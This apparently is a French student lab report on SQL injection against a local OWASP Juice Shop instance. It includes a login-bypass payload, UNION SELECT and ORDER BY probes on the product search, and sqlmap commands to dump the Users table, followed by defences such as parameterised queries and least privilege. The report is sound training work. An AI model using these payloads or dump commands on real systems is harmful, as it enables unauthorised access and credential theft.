Rapport - Injections SQL sur Juice Shop

Contexte
Application cible : OWASP Juice Shop, accessible en local sur http://127.0.0.1:3001
Outils utilises : Burp Suite (Proxy et Repeater), navigateur avec DevTools

Mission 1 : Bypass d authentification sur le login

Etape 1 - Interception
Requete normale interceptee dans Burp :

POST /rest/user/login HTTP/1.1
Host: 127.0.0.1:3001
Content-Type: application/json

Corps envoye :
email = admin@test.com
password = admin

Champs identifies : email et password, envoyes en JSON.

Etape 2 - Hypothese
Le backend construit probablement une requete du type :
SELECT * FROM Users WHERE email = email AND password = password

Etape 3 - Injection dans Repeater
Email modifie pour neutraliser la verification du mot de passe :

email = admin@juice-sh.op'--
password = anything

Resultat SQL theorique :
SELECT * FROM Users WHERE email = admin@juice-sh.op --  AND password = anything

Le double tiret commente la suite de la requete, donc la condition sur le mot de passe est ignoree. Seule la condition sur l email est evaluee.

Etape 4 - Resultat obtenu
Reponse HTTP 200 OK avec un token JWT valide.
Le JWT decode contient :
id 1
email admin@juice-sh.op
role admin
password (hash MD5)

Comparaison requete normale vs requete modifiee
Normale : email et password corrects attendus, sinon 401 Unauthorized
Modifiee : email injecte avec commentaire SQL, password ignore, reponse 200 avec acces admin

Etape 5 - Utilisation du token
Le token JWT recupere a ete utilise pour s authentifier :
- soit en l injectant dans le localStorage du navigateur via localStorage.setItem('token', ...)
- soit en l ajoutant comme header Authorization Bearer dans les requetes Burp suivantes

Verification possible via l appel a /rest/user/whoami avec le header Authorization.

Captures a conserver
1. Requete normale (login classique) et sa reponse 401
2. Requete modifiee (avec l injection dans email) et sa reponse 200 avec le token
3. Preuve de l acces admin (page administration ou whoami authentifie)


Mission 2 : Injection SQL sur la recherche de produits

Etape 1 - Localisation de la requete
Requete identifiee dans Burp (HTTP history, filtre products/search) :

GET /rest/products/search?q=pizza HTTP/1.1
Host: 127.0.0.1:3001

Le parametre q est envoye directement dans une requete SQL cote serveur.

Etape 2 - Provocation d une erreur controlee
Test avec une apostrophe simple :
q = xyz'

Resultat : reponse 200 avec data vide, pas d erreur visible directement avec une simple apostrophe seule.

Test avec fermeture des parentheses et UNION SELECT a 9 colonnes :
q = xyz')) UNION SELECT 1,2,3,4,5,6,7,8,9-- -

Resultat : erreur 500 SQLITE_ERROR, message :
SELECTs to the left and right of UNION do not have the same number of result columns

Cette erreur confirme l injection et revele meme la requete SQL complete construite par le serveur :
SELECT * FROM Products WHERE ((name LIKE '%xyz')) UNION SELECT 1,2,3,4,5,6,7,8,9-- -%' OR description LIKE '%xyz')) UNION SELECT 1,2,3,4,5,6,7,8,9-- -%') AND deletedAt IS NULL) ORDER BY name

On voit que la clause WHERE utilise deux parentheses imbriquees et deux conditions LIKE (name et description), d ou la necessite de fermer ces parentheses avant d injecter le UNION SELECT.

Etape 3 - Determination du nombre exact de colonnes (en cours)
Methode retenue : ORDER BY par dichotomie
q = xyz')) ORDER BY N-- -
en faisant varier N jusqu a obtenir une erreur de type ORDER BY term out of range.
Le dernier N qui fonctionne correspond au nombre exact de colonnes de la requete.

Prochaine etape : tester ORDER BY 1, 5, 9, 12 pour encadrer la valeur exacte, puis construire le UNION SELECT final avec le bon nombre de colonnes pour faire apparaitre des donnees choisies, par exemple email et password de la table Users a la place de deux colonnes texte (name et description).

Etape 4 - Verification avec sqlmap (a faire)
Commande de base :
sqlmap -u http://127.0.0.1:3001/rest/products/search?q=pizza -p q --batch --dbms=sqlite

Pour dumper directement la table Users une fois l injection confirmee :
sqlmap -u http://127.0.0.1:3001/rest/products/search?q=pizza -p q --batch --dbms=sqlite --dump -T Users

Objectif de la comparaison : verifier que sqlmap retrouve le meme type d injection (UNION based) et le meme nombre de colonnes que le raisonnement manuel. sqlmap automatise et accelere la dichotomie mais ne fait rien de plus que ce qui a ete fait a la main.


Defenses identifiees

Defense 1 - Corrige la faille
Requetes parametrees (prepared statements). L entree utilisateur ne doit jamais etre concatenee directement dans la chaine SQL. Avec un ORM comme Sequelize, utiliser les mecanismes natifs de parametrage (bindings, Op.like avec valeur liee) plutot que de construire la requete en assemblant des chaines de caracteres. Cela empeche structurellement l attaquant de modifier la structure de la requete, quelle que soit l entree fournie.

Defense 2 - Limite l impact si la premiere defense cede
Principe du moindre privilege sur le compte de connexion a la base de donnees utilise par l application. Ce compte ne devrait avoir acces qu aux tables et operations strictement necessaires au fonctionnement de la fonctionnalite concernee (par exemple uniquement SELECT sur la table Products pour l endpoint de recherche), sans acces aux tables sensibles comme Users ou a des operations de modification ou suppression. Ainsi, meme si une injection reussit techniquement, la surface d impact reste limitee.

Remarque complementaire
Les messages d erreur SQL affiches en clair (comme observe ici avec le message SQLITE_ERROR complet et la requete SQL exposee) facilitent grandement le travail de l attaquant, notamment pour determiner le nombre de colonnes. En production, ces messages devraient etre generiques, sans revéler la structure de la requete.

Conclusion partielle
Raisonnement manuel permettant d expliquer precisement chaque etape de l injection, de la confirmation de la faille jusqu a la construction du payload UNION. L etape de determination finale du nombre de colonnes et l extraction effective d une donnee choisie restent a finaliser, suivies de la comparaison avec la sortie de sqlmap.
